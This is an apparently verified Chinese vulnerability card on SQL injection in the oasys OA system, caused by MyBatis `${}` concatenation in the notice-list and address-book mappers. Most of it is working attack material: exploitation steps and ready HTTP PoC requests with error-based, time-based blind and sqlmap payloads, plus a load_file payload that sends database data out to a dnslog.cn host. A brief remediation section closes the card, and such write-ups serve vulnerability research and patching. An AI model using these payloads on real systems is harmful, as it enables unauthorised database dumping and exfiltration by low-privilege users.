---
id: web-generic-sqli-oasys-mybatis-dollar-notice-address-injection
title: oasys OA MyBatis $ 拼接注入：通知列表 sortMyNotice 的 baseKey 与通讯录 allDirector 的 alph/outtype 可报错/时间盲注，登录职工即可打
type: scenario
domain: web
path: web/generic/sqli
technique: oasys-mybatis-dollar-concat-notice-address-sqli
aliases:
- oasys SQL 注入
- oa_system 注入
- MyBatis dollar 拼接注入
- notice-mapper sortMyNotice
- address-mapper allDirector
- informlistpaging baseKey
tags:
- java
- springboot
- mybatis
- sqli
- oasys
- oa
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V787
  verified_at: '2026-11-14T22:32:04+08:00'
  notes: 已对照原文与61张图核对：notice-mapper sortMyNotice n.title LIKE '%${baseKey}%'（图01/32/34）、InformController /informmanagepaging 与 /informlistpaging 的 baseKey→nm.sortMyNotice（图02/31/35）、extractvalue 报错回显 ~root@localhost（图36）、SLEEP 时间盲注与 sqlmap MySQL>=5.0.12（图33/37）、address-mapper allDirector 的 ${pinyin}/${outtype}/5处${baseKey}（图04/40）、AddrController /outaddresspaging alph→allDirector（图05/41/42）、sqlmap 布尔/时间盲注与 retrieed 16 库（图43）、load_file+dnslog 带外命中 i4597y.dnslog.cn（图03/07/08）。未验证点：未本机复跑；原文抓包会话权限未逐一确认（两控制器仅 @SessionAttribute(userId) 无角色校验）；无版本号未设 affected_versions。dedup new/related（spring-rbac ${}卡 cos0.89 不同产品、MyBatis 全语句卡不同 sink），dup-scan 无本卡 pair。
---

## 一句话结论

开源 OA 项目 oasys（SpringBoot + MyBatis）的 mapper 在模糊查询里用 `${}` 直接拼接用户输入：通知列表 `NoticeMapper.sortMyNotice` 的 `baseKey`（前台 `/informlistpaging`、`/informmanagepaging`）与通讯录 `AddressMapper.allDirector` 的 `pinyin`/`outtype`/`baseKey`（前台 `/outaddresspaging` 的 `alph` 等参数）都未参数化；任意登录职工用 `'` 闭合即可报错注入（原文 `extractvalue` 回显 `root@localhost`）、时间盲注（`SLEEP(5)`）或 DNS 带外，sqlmap 可完整跑库。

## 原理

- **${} 与 #{} 的区别**：MyBatis 的 `#{}` 走预编译占位符，`${}` 是字面量文本替换。oasys 的 `notice-mapper.xml` 中 `sortMyNotice` 写的是 `and n.title LIKE '%${baseKey}%'`，`address-mapper.xml` 的 `allDirector` 有多处 `${}`：`d.pinyin LIKE '${pinyin}%'`、`u.catalog_name = '${outtype}'`、以及 `baseKey` 的 5 个 `LIKE '%${baseKey}%'` 拼接——用户输入原样进入 SQL。
- **参数可达性**：`InformController` 的 `inform()`/`informListPaging()` 接收 `@RequestParam baseKey` 并调用 `nm.sortMyNotice(userId, baseKey, type, status, time)`；`AddrController.outAddress()` 接收 `baseKey/outtype/alph` 并调用 `addressService.amAllDirector(userId, alph, outtype, baseKey)`（`alph` 对应 mapper 的 `pinyin`）。两个控制器都只要求 `@SessionAttribute("userId")`，即任意低权限职工账号可访问。
- **注入效果**：`LIKE '%<payload>%'` 语境用单引号闭合即可；Spring Boot 默认把 MyBatis 异常带 SQL 语句打到响应/日志，`extractvalue` 报错可回显 `user()`；无回显时 `SLEEP()` 时间盲注或 `load_file(concat('\\\\',(select ...),'.dnslog.cn\\abc'))` 的 DNS 带外均可，`%` 可补在 payload 尾部闭合 LIKE（如 `alph=%' AND SLEEP(5) AND 'Pbkz%'='Pbkz`）。
- **为什么危害放大**：同样的 `${}` 模式在多个 mapper 中出现，说明是项目级编码习惯；一个低权限职工账号即可拖库（admin 密码哈希、流程/报销数据等），是内网横向与审批流伪造的起点。

## 触发条件

- oasys（oa_system）部署可访问，且存在上述 mapper 实现（原文 commit 环境）。
- 拥有任一可登录的低权限职工账号（系统内默认/后台新建均可）。
- 数据库为 MySQL（原文 `root@localhost`，5.0.12+ 支持 SLEEP）。

## 利用步骤

1. 登录任意低权限账号，打开通知列表 `/informlistpaging`，确认 `baseKey` 搜索参数回显于 `LIKE`。
2. 报错注入：`/informlistpaging?baseKey=1' and (select extractvalue("0x7e",concat('~',(select user()))))a and '1'='1`，响应/日志出现 `XPATH syntax error: '~root@localhost'`。
3. 时间盲注确认：`baseKey=1' and (select * from(select(sleep(2)))a) and '1'='1%23`，页面延迟约 2 秒；或用 sqlmap `-r` 跑 `--dbs --current-db`。
4. 通讯录同法：`/outaddresspaging?alph=%' AND SLEEP(5) AND 'Pbkz%'='Pbkz`（sqlmap 自动识别 boolean/time-based blind），`outtype`/`baseKey` 同样是注入点。
5. 扩展：`load_file()` 拼 DNSLog 域名做带外（原文 `i4597y.dnslog.cn` 命中），或在可堆叠/可写场景尝试写文件；按库表拖 `user`、`notice`、`process` 等敏感数据。

## PoC

```text
# 通知列表报错注入（低权限会话）
GET /informlistpaging?baseKey=1' and (select extractvalue("0x7e",concat('~',(select user()))))a and '1'='1 HTTP/1.1
Cookie: JSESSIONID=<低权限会话>

# 通知列表时间盲注
GET /informlistpaging?baseKey=1' and (select * from(select(sleep(2)))a) and '1'='1%23 HTTP/1.1

# 通讯录时间盲注（sqlmap 识别点）
GET /outaddresspaging?alph=%' AND SLEEP(5) AND 'Pbkz%'='Pbkz HTTP/1.1

# DNS 带外
GET /outaddresspaging?alph=1'+and+updatexml(1,concat(1,load_file(concat('\\\\',(select+hex(user())),'.xxxx.dnslog.cn\\abc'))),3)+and+'1'='1 HTTP/1.1
```

## 变体与关联

- 变体：`type/status/time` 等参数虽为 Integer 但若走 `${}` 亦有风险；同一项目其他 `${}` 位置可用全局搜索 `mappers/*.xml` 发现。
- 关联：[[web-generic-sqli-error-based-extraction]]（报错注入通法）；[[web-generic-sqli-mysql-load-data-infile-file-read]]（有 FILE 权限时的文件读取替代）。
- 边界：需登录职工账号；报错是否回显取决于全局异常处理器配置（本项目默认把 SQL/异常打到日志/页面）。

## 检测与防御

- mapper 全部改用 `#{}`；确实需要动态列/排序时用白名单枚举。
- 全局异常处理屏蔽 MyBatis 异常与 SQL 原文；生产关闭 SQL 调试输出。
- 对 `baseKey/alph/outtype` 做长度与字符白名单校验；WAF 可作辅助。
- 升级/重构 oasys，代码审计时优先排查 `mappers/*.xml` 中的 `${}`。
